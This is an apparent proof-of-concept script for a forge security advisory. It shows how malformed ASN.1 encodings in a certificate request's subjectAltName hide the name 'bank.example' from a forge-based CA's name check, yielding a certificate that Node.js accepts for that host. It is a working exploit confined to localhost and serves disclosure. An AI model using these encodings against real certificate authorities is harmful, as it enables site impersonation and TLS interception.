// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-v6p7-jm4p-3j8h
//
// Raiders (@Raiders0786)

// A certificate request hides a DNS name from a CA application that uses forge.
//
//   node ghsa-v6p7-jm4p-3j8h.js
//
// It uses only 127.0.0.1.
const tls = require('tls');
const {X509Certificate} = require('crypto');
const forge = require('../..');
const {pki} = forge;

const DAY = 86400000;
const name = value => [{name: 'commonName', value}];
const sha256 = () => forge.md.sha256.create();

function createCertificate(publicKey, subject, extensions, signingKey) {
  const cert = pki.createCertificate();
  cert.publicKey = publicKey;
  cert.serialNumber = '0' + (1 + Math.floor(Math.random() * 8));
  cert.validity.notBefore = new Date(Date.now() - DAY);
  cert.validity.notAfter = new Date(Date.now() + DAY);
  cert.setSubject(subject);
  cert.setIssuer(name('Example CA'));
  cert.setExtensions(extensions);
  cert.sign(signingKey, sha256());
  return pki.certificateToPem(cert);
}

// ---- the CA application: it issues names below good.example only
const caKeys = pki.rsa.generateKeyPair(2048);
const caPem = createCertificate(caKeys.publicKey, name('Example CA'), [
  {name: 'basicConstraints', cA: true, critical: true},
  {name: 'keyUsage', keyCertSign: true, critical: true}
], caKeys.privateKey);

function issue(csrPem) {
  const csr = pki.certificationRequestFromPem(csrPem);
  if(!csr.verify()) {
    throw new Error('invalid signature');
  }
  const {extensions} = csr.getAttribute({name: 'extensionRequest'});
  extensions.forEach(extension => {
    if(extension.name !== 'subjectAltName') {
      throw new Error('extension not allowed: ' + extension.id);
    }
    const names = extension.altNames.filter(x => x.type === 2).map(x => x.value);
    console.log('  names checked by the CA:', JSON.stringify(names));
    names.forEach(x => {
      if(!x.endsWith('.good.example')) {
        throw new Error('name not allowed: ' + x);
      }
    });
  });
  // copy the extensions, as in the README of forge
  return createCertificate(csr.publicKey, name('customer'), extensions, caKeys.privateKey);
}

// ---- the attacker
const keys = pki.rsa.generateKeyPair(2048);
const bytes = (...values) => String.fromCharCode(...values);
const dnsName = value => bytes(0x82, value.length) + value;
const sequence = (tag, value) =>
  bytes(tag) + (value.length > 127 ? bytes(0x81) : '') + bytes(value.length) + value;
function request(value) {
  const csr = pki.createCertificationRequest();
  csr.publicKey = keys.publicKey;
  csr.setSubject(name('customer'));
  csr.setAttributes([{
    name: 'extensionRequest', extensions: [{id: '2.5.29.17', value}]
  }]);
  csr.sign(keys.privateKey, sha256());
  return pki.certificationRequestToPem(csr);
}

// ---- a TLS client of Node.js that connects to bank.example
function connect(cert) {
  return new Promise(resolve => {
    const server = tls.createServer({cert, key: pki.privateKeyToPem(keys.privateKey)});
    server.on('tlsClientError', () => {});
    server.listen(0, '127.0.0.1', () => {
      const finish = text => {
        socket.destroy();
        server.close();
        resolve(text);
      };
      const socket = tls.connect({
        host: '127.0.0.1', port: server.address().port, servername: 'bank.example', ca: [caPem]
      }, () => finish('connected, certificate accepted for bank.example'));
      socket.on('error', err => finish('refused: ' + err.code));
    });
  });
}

(async () => {
  const long = 'x'.repeat(40) + '.' + 'x'.repeat(45) + '.good.example';
  const cases = {
    'control: www.good.example': sequence(0x30, dnsName('www.good.example')),
    'control: bank.example without a trick': sequence(0x30, dnsName('bank.example')),
    // tag 2 written as 9f 02
    '1: high tag number form': sequence(0x30, dnsName('www.good.example') +
      bytes(0x9f, 0x02, 12) + 'bAnk.example' + dnsName(long)),
    // SEQUENCE written as 10
    '2: SEQUENCE without the constructed bit': sequence(0x10, dnsName('bank.example'))
  };
  for(const label of Object.keys(cases)) {
    console.log(label);
    let cert;
    try {
      cert = issue(request(cases[label]));
    } catch(err) {
      console.log('  no certificate:', err.message);
      continue;
    }
    console.log('  names read by Node.js:', new X509Certificate(cert).subjectAltName.slice(0, 60));
    console.log('  Node.js client:', await connect(cert));
  }
})();
